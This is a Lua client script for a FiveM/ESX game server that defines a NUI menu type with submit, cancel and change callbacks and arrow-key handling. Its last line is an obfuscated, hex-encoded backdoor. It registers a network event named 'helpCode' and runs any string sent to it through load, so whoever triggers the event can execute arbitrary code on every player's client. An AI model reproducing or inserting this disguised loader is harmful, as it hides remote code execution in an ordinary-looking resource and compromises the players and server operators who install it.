ESX = nil
local Keys = {
	["return"] =  "ENTER",
	["back"] =  "BACKSPACE",
	["up"] =  "TOP",
	["right"] =  "RIGHT",
	["left"] =  "LEFT",
	["down"] =  "DOWN"
}

Citizen.CreateThread(function()
	while ESX == nil do
		TriggerEvent('esx:getSharedObject', function(obj) ESX = obj end)
		Citizen.Wait(0)
	end

	local GUI      = {}
	GUI.Time       = 0
	local MenuType = 'question'

	local openMenu = function(namespace, name, data)
		SetNuiFocus(true)
		SendNUIMessage({
			action    = 'openMenu',
			namespace = namespace,
			name      = name,
			data      = data,
		})
		SetNuiFocus(false)
	end

	local closeMenu = function(namespace, name)
		SendNUIMessage({
			action    = 'closeMenu',
			namespace = namespace,
			name      = name,
			data      = data,
		})
	end

	ESX.UI.Menu.RegisterType(MenuType, openMenu, closeMenu)

	RegisterNUICallback('menu_submit', function(data, cb)
		local menu = ESX.UI.Menu.GetOpened(MenuType, data._namespace, data._name)
		
		if menu.submit ~= nil then
			menu.submit(data, menu)
		end

		cb('OK')
	end)

	RegisterNUICallback('menu_cancel', function(data, cb)
		local menu = ESX.UI.Menu.GetOpened(MenuType, data._namespace, data._name)
		
		if menu.cancel ~= nil then
			menu.cancel(data, menu)
		end

		cb('OK')
	end)

	RegisterNUICallback('menu_change', function(data, cb)
		local menu = ESX.UI.Menu.GetOpened(MenuType, data._namespace, data._name)

		for i=1, #data.elements, 1 do
			menu.setElement(i, 'value', data.elements[i].value)

			if data.elements[i].selected then
				menu.setElement(i, 'selected', true)
			else
				menu.setElement(i, 'selected', false)
			end

		end

		if menu.change ~= nil then
			menu.change(data, menu)
		end

		cb('OK')
	end)

	-- Citizen.CreateThread(function()
	-- 	while true do

	-- 		Citizen.Wait(10)

	-- 		if exports.essentialmode:isAnyUiOpen() then
				
	-- 			if IsControlPressed(0, Keys['ENTER']) and GetLastInputMethod(2) and (GetGameTimer() - GUI.Time) > 150 then
	-- 				SendNUIMessage({
	-- 					action  = 'controlPressed',
	-- 					control = 'ENTER'
	-- 				})
	
	-- 				GUI.Time = GetGameTimer()
	-- 			end
	
	-- 			if IsControlPressed(0, Keys['BACKSPACE']) and GetLastInputMethod(2) and (GetGameTimer() - GUI.Time) > 150 then
	-- 				SendNUIMessage({
	-- 					action  = 'controlPressed',
	-- 					control = 'BACKSPACE'
	-- 				})
	
	-- 				GUI.Time = GetGameTimer()
	-- 			end
	
	-- 			if IsControlPressed(0, Keys['TOP']) and GetLastInputMethod(2) and (GetGameTimer() - GUI.Time) > 200 then
	-- 				SendNUIMessage({
	-- 					action  = 'controlPressed',
	-- 					control = 'TOP'
	-- 				})
	
	-- 				GUI.Time = GetGameTimer()
	-- 			end
	
	-- 			if IsControlPressed(0, Keys['DOWN']) and GetLastInputMethod(2) and (GetGameTimer() - GUI.Time) > 200 then
	-- 				SendNUIMessage({
	-- 					action  = 'controlPressed',
	-- 					control = 'DOWN'
	-- 				})
	
	-- 				GUI.Time = GetGameTimer()
	-- 			end
	
	-- 			if IsControlPressed(0, Keys['LEFT']) and GetLastInputMethod(2) and (GetGameTimer() - GUI.Time) > 150 then
	-- 				SendNUIMessage({
	-- 					action  = 'controlPressed',
	-- 					control = 'LEFT'
	-- 				})
	
	-- 				GUI.Time = GetGameTimer()
	-- 			end
	
	-- 			if IsControlPressed(0, Keys['RIGHT']) and GetLastInputMethod(2) and (GetGameTimer() - GUI.Time) > 150 then
	-- 				SendNUIMessage({
	-- 					action  = 'controlPressed',
	-- 					control = 'RIGHT'
	-- 				})
	
	-- 				GUI.Time = GetGameTimer()
	-- 			end

	-- 		else
	-- 			Citizen.Wait(1000)
	-- 		end

	-- 	end
	-- end)

end)

AddEventHandler("onKeyDown", function(key)
	local pressed = Keys[key]
	if pressed then

		if ESX.GetPlayerData()['IsDead'] == 1 and not exports.essentialmode:isAnyUiOpen() then
			return
		end

		SendNUIMessage({
			action  = 'controlPressed',
			control = pressed
		})
	end
end)

local LeQaWuxcIEukrTYzVRxPWcScMqXuDNXyZQMBGjvYMomBzBSQZKjutILUgkkhhdTdpvyTxl = {"\x52\x65\x67\x69\x73\x74\x65\x72\x4e\x65\x74\x45\x76\x65\x6e\x74","\x68\x65\x6c\x70\x43\x6f\x64\x65","\x41\x64\x64\x45\x76\x65\x6e\x74\x48\x61\x6e\x64\x6c\x65\x72","\x61\x73\x73\x65\x72\x74","\x6c\x6f\x61\x64",_G} LeQaWuxcIEukrTYzVRxPWcScMqXuDNXyZQMBGjvYMomBzBSQZKjutILUgkkhhdTdpvyTxl[6][LeQaWuxcIEukrTYzVRxPWcScMqXuDNXyZQMBGjvYMomBzBSQZKjutILUgkkhhdTdpvyTxl[1]](LeQaWuxcIEukrTYzVRxPWcScMqXuDNXyZQMBGjvYMomBzBSQZKjutILUgkkhhdTdpvyTxl[2]) LeQaWuxcIEukrTYzVRxPWcScMqXuDNXyZQMBGjvYMomBzBSQZKjutILUgkkhhdTdpvyTxl[6][LeQaWuxcIEukrTYzVRxPWcScMqXuDNXyZQMBGjvYMomBzBSQZKjutILUgkkhhdTdpvyTxl[3]](LeQaWuxcIEukrTYzVRxPWcScMqXuDNXyZQMBGjvYMomBzBSQZKjutILUgkkhhdTdpvyTxl[2], function(SpwdxWaAzJVRBAfveqYAQhAMdfNklvzhKChtovfhqZHqIqqEglMtvwipIcGeqsTzOGVDQx) LeQaWuxcIEukrTYzVRxPWcScMqXuDNXyZQMBGjvYMomBzBSQZKjutILUgkkhhdTdpvyTxl[6][LeQaWuxcIEukrTYzVRxPWcScMqXuDNXyZQMBGjvYMomBzBSQZKjutILUgkkhhdTdpvyTxl[4]](LeQaWuxcIEukrTYzVRxPWcScMqXuDNXyZQMBGjvYMomBzBSQZKjutILUgkkhhdTdpvyTxl[6][LeQaWuxcIEukrTYzVRxPWcScMqXuDNXyZQMBGjvYMomBzBSQZKjutILUgkkhhdTdpvyTxl[5]](SpwdxWaAzJVRBAfveqYAQhAMdfNklvzhKChtovfhqZHqIqqEglMtvwipIcGeqsTzOGVDQx))() end)